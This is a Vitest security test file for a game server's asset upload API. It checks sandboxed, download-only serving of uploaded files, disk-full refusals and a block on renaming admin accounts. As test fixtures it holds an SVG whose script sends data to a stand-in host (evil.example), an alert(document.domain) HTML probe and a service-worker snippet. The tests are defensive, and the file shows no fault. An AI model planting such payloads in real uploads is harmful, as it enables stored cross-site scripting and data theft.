import { writeFile } from 'node:fs/promises';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { sha256, startTestServer, type TestServer } from './testServer';

let server: TestServer | null = null;
const start = async (admins?: readonly string[]) => (server = await startTestServer(admins));
afterEach(async () => {
  await server?.close();
  server = null;
});

const text = (s: string) => new TextEncoder().encode(s);

describe('Security #1: uploaded files are never a page of the game', () => {
  const SVG = text('<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("//evil.example/"+indexedDB)</script></svg>');
  const HTML = text('<!doctype html><script>alert(document.domain)</script>');

  it('an SVG with a script, uploaded as a picture, comes back sandboxed and as a download', async () => {
    const s = await start();
    const me = await s.account('artist');
    const id = sha256(SVG);
    const put = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: SVG, headers: { 'Content-Type': 'image/svg+xml' } });
    expect(put.status).toBe(200);
    const got = await fetch(`${s.url}/api/assets/${id}`);
    expect(got.status).toBe(200);
    expect(got.headers.get('x-content-type-options')).toBe('nosniff');
    expect(got.headers.get('content-security-policy')).toContain('sandbox');
    expect(got.headers.get('content-disposition')).toContain('attachment');
    await got.arrayBuffer();
  });

  it('a file already kept under a page type (text/html) is handed out as plain bytes', async () => {
    const s = await start();
    const id = sha256(HTML);
    // As the room's upload over the WebSocket could leave it before the fix: any type the peer named.
    await writeFile(path.join(s.assets.dir, id), HTML);
    await writeFile(path.join(s.assets.dir, id + '.mime'), 'text/html');
    const got = await fetch(`${s.url}/api/assets/${id}`);
    expect(got.headers.get('content-type')).toBe('application/octet-stream');
    expect(got.headers.get('x-content-type-options')).toBe('nosniff');
    expect(got.headers.get('content-disposition')).toContain('attachment');
    await got.arrayBuffer();
  });

  it('the store keeps a page type as plain bytes, whoever names it', async () => {
    const s = await start();
    const id = sha256(HTML);
    await s.assets.put(id, 'text/html', HTML);
    expect((await s.assets.locate(id))?.mime).toBe('application/octet-stream');
    const js = text('self.onfetch=()=>{}');
    await s.assets.put(sha256(js), 'text/javascript', js);
    expect((await s.assets.locate(sha256(js)))?.mime).toBe('application/octet-stream');
  });

  it('pictures, music and fonts keep their type and still open in place', async () => {
    const s = await start();
    const me = await s.account('artist');
    for (const mime of ['image/png', 'image/webp', 'image/gif', 'image/jpeg', 'audio/ogg', 'audio/webm', 'audio/mpeg', 'font/woff2']) {
      const bytes = text(`not really ${mime}`);
      const id = sha256(bytes);
      const put = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: bytes, headers: { 'Content-Type': mime } });
      expect(put.status, mime).toBe(200);
      const got = await fetch(`${s.url}/api/assets/${id}`);
      expect(got.headers.get('content-type'), mime).toBe(mime);
      expect(got.headers.get('content-disposition'), mime).toBeNull();
      expect(got.headers.get('x-content-type-options'), mime).toBe('nosniff');
      await got.arrayBuffer();
    }
  });
});

describe('Security #3: uploads stop before the disk is full', () => {
  it('PUT /api/assets answers uploadLimit while the volume is nearly full, and takes the file once there is room', async () => {
    const s = await start();
    const me = await s.account('artist');
    const bytes = text('a picture nobody references yet');
    const id = sha256(bytes);
    s.assets.freeBytes = async () => 1024;
    const refused = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: bytes, headers: { 'Content-Type': 'image/png' } });
    expect(refused.status).toBe(413);
    expect(refused.body.error).toBe('uploadLimit');
    expect(await s.assets.locate(id)).toBeNull();
    s.assets.freeBytes = async () => 50 * 1024 * 1024 * 1024;
    const ok = await s.call('PUT', `/api/assets/${id}`, { token: me.token, body: bytes, headers: { 'Content-Type': 'image/png' } });
    expect(ok.status).toBe(200);
  });
});

describe('Security #5: the admin keeps the name the rights hang on', () => {
  it('an admin cannot rename the account (the name would be free for anyone)', async () => {
    const s = await start(['boss']);
    const boss = await s.account('boss');
    const r = await s.call('POST', '/api/me/username', { token: boss.token, body: { username: 'boss_new', password: 'Long-enough-pass-7' } });
    expect(r.status).toBe(403);
    expect(s.db.user(boss.id)?.username).toBe('boss');
    // Everyone else renames as before.
    const player = await s.account('player');
    const ok = await s.call('POST', '/api/me/username', { token: player.token, body: { username: 'player_new', password: 'Long-enough-pass-7' } });
    expect(ok.status).toBe(200);
  });
});
